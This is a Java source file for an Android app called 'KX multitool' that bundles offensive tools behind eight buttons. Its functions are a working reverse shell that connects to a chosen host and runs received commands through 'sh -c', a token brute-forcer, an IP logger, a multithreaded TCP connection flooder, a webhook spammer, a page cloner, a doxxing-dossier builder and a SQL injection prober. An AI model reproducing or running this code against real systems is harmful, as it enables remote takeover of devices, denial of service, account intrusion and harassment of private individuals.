package com.kx.multitool;

import android.app.Activity;
import android.app.AlertDialog;
import android.os.Bundle;
import android.text.InputType;
import android.view.View;
import android.widget.*;
import java.io.*;
import java.net.*;
import java.util.concurrent.*;
import java.util.concurrent.atomic.*;

public class MainActivity extends Activity {

    TextView out;

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);
        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setPadding(32, 32, 32, 32);

        ScrollView sv = new ScrollView(this);
        out = new TextView(this);
        out.setTextSize(12f);
        out.setText("[KX] multitool\n");
        sv.addView(out);
        root.addView(sv, new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, 0, 1f));

        String[] names = {
            "1 backdoor", "2 brute", "3 ipgrab", "4 dos",
            "5 webhook", "6 cloner", "7 dox", "8 sqltest"
        };
        for (int i = 0; i < names.length; i++) {
            final int id = i + 1;
            Button btn = new Button(this);
            btn.setText(names[i]);
            btn.setOnClickListener(new View.OnClickListener() {
                public void onClick(View v) { run(id); }
            });
            root.addView(btn);
        }
        setContentView(root);
    }

    void log(final String s) {
        runOnUiThread(new Runnable() {
            public void run() { out.append(s + "\n"); }
        });
    }

    String ask(String title, String hint) {
        final EditText e = new EditText(this);
        e.setInputType(InputType.TYPE_CLASS_TEXT);
        if (hint != null && !hint.isEmpty()) e.setHint(hint);
        final AtomicReference<String> res = new AtomicReference<>(null);
        final CountDownLatch latch = new CountDownLatch(1);
        runOnUiThread(new Runnable() {
            public void run() {
                new AlertDialog.Builder(MainActivity.this)
                    .setTitle(title)
                    .setView(e)
                    .setCancelable(false)
                    .setPositiveButton("OK", (d, w) -> {
                        res.set(e.getText().toString());
                        latch.countDown();
                    })
                    .setNegativeButton("Cancel", (d, w) -> {
                        latch.countDown();
                    })
                    .show();
            }
        });
        try { latch.await(); } catch (Exception ex) {}
        return res.get();
    }

    void run(final int id) {
        new Thread(new Runnable() {
            public void run() {
                try {
                    switch (id) {
                        case 1: backdoor(); break;
                        case 2: brute(); break;
                        case 3: ipGrab(); break;
                        case 4: dos(); break;
                        case 5: webhook(); break;
                        case 6: clone(); break;
                        case 7: dox(); break;
                        case 8: sqltest(); break;
                    }
                } catch (Throwable t) {
                    log("[!] " + t.getMessage());
                }
            }
        }).start();
    }

    void backdoor() {
        String host = ask("listener host", "192.168.1.50");
        if (host == null) return;
        String ps = ask("port", "4444");
        if (ps == null) return;
        int port;
        try { port = Integer.parseInt(ps); } catch (Exception e) { return; }
        log("[*] connecting " + host + ":" + port);
        try (Socket s = new Socket(host, port)) {
            log("[+] connected");
            BufferedReader in = new BufferedReader(
                    new InputStreamReader(s.getInputStream()));
            OutputStream os = s.getOutputStream();
            String cmd;
            while ((cmd = in.readLine()) != null) {
                log("$ " + cmd);
                if (cmd.equals("exit") || cmd.equals("quit")) break;
                try {
                    Process p = Runtime.getRuntime().exec(
                            new String[]{"sh", "-c", cmd});
                    ByteArrayOutputStream buf = new ByteArrayOutputStream();
                    InputStream is = p.getInputStream();
                    int c;
                    while ((c = is.read()) != -1) buf.write(c);
                    p.waitFor();
                    os.write(buf.toByteArray());
                    os.flush();
                } catch (Exception e) {
                    os.write(("[err] " + e.getMessage()).getBytes());
                    os.flush();
                }
            }
            s.close();
            log("[*] closed");
        } catch (Exception e) { log("[!] " + e.getMessage()); }
    }

    void brute() {
        String url = ask("POST url", "http://...");
        if (url == null) return;
        String tmpl = ask("body (use {{TOKEN}})", "{\"token\":\"{{TOKEN}}\"}");
        if (tmpl == null) return;
        String words = ask("wordlist (comma)", "123456,password,letmein");
        if (words == null) return;

        int tried = 0;
        for (String w : words.split(",")) {
            String cand = w.trim();
            String body = tmpl.replace("{{TOKEN}}", cand);
            try {
                HttpURLConnection c =
                    (HttpURLConnection) new URL(url).openConnection();
                c.setRequestMethod("POST");
                c.setDoOutput(true);
                c.setRequestProperty("Content-Type", "application/json");
                c.getOutputStream().write(body.getBytes());
                int code = c.getResponseCode();
                c.disconnect();
                tried++;
                if (code == 200 || code == 201) {
                    log("[+] HIT: " + cand + " (status " + code + ")");
                    return;
                }
            } catch (Exception e) {
                log("[!] " + e.getMessage());
            }
            try { Thread.sleep(50); } catch (Exception e) {}
            if (tried % 50 == 0) log("[*] " + tried + " tried");
        }
        log("[*] done. " + tried + " candidates");
    }

    void ipGrab() {
        String ps = ask("listen port", "8080");
        if (ps == null) return;
        int port;
        try { port = Integer.parseInt(ps); } catch (Exception e) { return; }
        log("[*] listening :" + port);
        try {
            ServerSocket srv = new ServerSocket(port);
            while (true) {
                Socket c = srv.accept();
                String ip = c.getInetAddress().getHostAddress();
                int p = c.getPort();
                log("[+] " + ip + ":" + p + "  " +
                        (System.currentTimeMillis() / 1000));
                String resp = "HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nok";
                c.getOutputStream().write(resp.getBytes());
                c.close();
            }
        } catch (Exception e) { log("[!] " + e.getMessage()); }
    }

    void dos() {
        String host = ask("target host", "127.0.0.1");
        if (host == null) return;
        String ps = ask("port", "80"); if (ps == null) return;
        String ts = ask("threads", "16"); if (ts == null) return;
        String ss = ask("seconds", "30"); if (ss == null) return;
        int port, threads, secs;
        try {
            port = Integer.parseInt(ps);
            threads = Integer.parseInt(ts);
            secs = Integer.parseInt(ss);
        } catch (Exception e) { return; }

        log("[*] flooding " + host + ":" + port + " " + secs + "s, " +
                threads + " threads");
        final AtomicInteger sent = new AtomicInteger(0);
        final AtomicBoolean stop = new AtomicBoolean(false);

        for (int i = 0; i < threads; i++) {
            new Thread(new Runnable() {
                public void run() {
                    while (!stop.get()) {
                        try {
                            Socket s = new Socket();
                            s.connect(new InetSocketAddress(host, port), 1000);
                            s.close();
                            sent.incrementAndGet();
                        } catch (Exception e) {}
                    }
                }
            }).start();
        }
        try { Thread.sleep(secs * 1000L); } catch (Exception e) {}
        stop.set(true);
        log("[+] sent " + sent.get() + " connections");
    }

    void webhook() {
        String url = ask("webhook url", "https://..."); if (url == null) return;
        String payload = ask("json payload", "{\"content\":\"hi\"}");
        if (payload == null) return;
        String cs = ask("count", "10"); if (cs == null) return;
        String ds = ask("delay ms", "500"); if (ds == null) return;
        int count, delayMs;
        try {
            count = Integer.parseInt(cs);
            delayMs = Integer.parseInt(ds);
        } catch (Exception e) { return; }

        int sent = 0;
        for (int i = 0; i < count; i++) {
            try {
                HttpURLConnection c =
                    (HttpURLConnection) new URL(url).openConnection();
                c.setRequestMethod("POST");
                c.setDoOutput(true);
                c.setRequestProperty("Content-Type", "application/json");
                c.getOutputStream().write(payload.getBytes());
                c.getResponseCode();
                c.disconnect();
                sent++;
            } catch (Exception e) {
                log("[!] " + i + ": " + e.getMessage());
            }
            if (delayMs > 0) try { Thread.sleep(delayMs); } catch (Exception e) {}
        }
        log("[+] sent " + sent + "/" + count);
    }

    void clone() {
        String url = ask("url", "https://example.com"); if (url == null) return;
        try {
            HttpURLConnection c =
                (HttpURLConnection) new URL(url).openConnection();
            c.setRequestProperty("User-Agent", "Mozilla/5.0");
            InputStream is = c.getInputStream();
            ByteArrayOutputStream buf = new ByteArrayOutputStream();
            int ch;
            while ((ch = is.read()) != -1) buf.write(ch);
            c.disconnect();
            File out = new File(getFilesDir(), "index.html");
            FileOutputStream fo = new FileOutputStream(out);
            fo.write(buf.toByteArray());
            fo.close();
            log("[+] saved " + buf.size() + " bytes -> " +
                    out.getAbsolutePath());
        } catch (Exception e) { log("[!] " + e.getMessage()); }
    }

    void dox() {
        String doc = ask("template", "# {{name}}\nEmail: {{email}}");
        if (doc == null) return;
        while (true) {
            String kv = ask("field (key=value, empty=stop)", ""); if (kv == null) break;
            if (kv.trim().isEmpty()) break;
            int eq = kv.indexOf('=');
            if (eq < 0) continue;
            String k = kv.substring(0, eq);
            String v = kv.substring(eq + 1);
            doc = doc.replace("{{" + k + "}}", v);
        }
        try {
            File out = new File(getFilesDir(), "dox.md");
            FileOutputStream fo = new FileOutputStream(out);
            fo.write(doc.getBytes());
            fo.close();
            log("[+] wrote " + out.getAbsolutePath());
        } catch (Exception e) { log("[!] " + e.getMessage()); }
    }

    void sqltest() {
        String url = ask("base url (no query)", "http://..."); if (url == null) return;
        String param = ask("param name", "q"); if (param == null) return;

        String[] payloads = {"'", "\"", "'--", "';--",
            "1' AND '1'='1", "1' AND '1'='2",
            "' OR SLEEP(2)--", "' UNION SELECT NULL--"};
        String[] sigs = {"SQL syntax", "mysql_fetch", "ORA-", "PostgreSQL",
            "SQLite", "ODBC", "unclosed quotation",
            "You have an error in your SQL"};

        for (String p : payloads) {
            String sep = url.contains("?") ? "&" : "?";
            String full = url + sep + param + "=" +
                    URLEncoder.encode(p, "UTF-8");
            try {
                HttpURLConnection c =
                    (HttpURLConnection) new URL(full).openConnection();
                c.setRequestProperty("User-Agent", "Mozilla/5.0");
                InputStream is = c.getInputStream();
                ByteArrayOutputStream buf = new ByteArrayOutputStream();
                int ch;
                while ((ch = is.read()) != -1) buf.write(ch);
                c.disconnect();
                String body = new String(buf.toByteArray());
                for (String s : sigs) {
                    if (body.contains(s)) {
                        log("[+] possible SQLi: `" + p + "` -> `" + s + "`");
                        return;
                    }
                }
            } catch (Exception e) {
                log("[!] " + p + ": " + e.getMessage());
            }
        }
        log("[-] no obvious errors");
    }
}
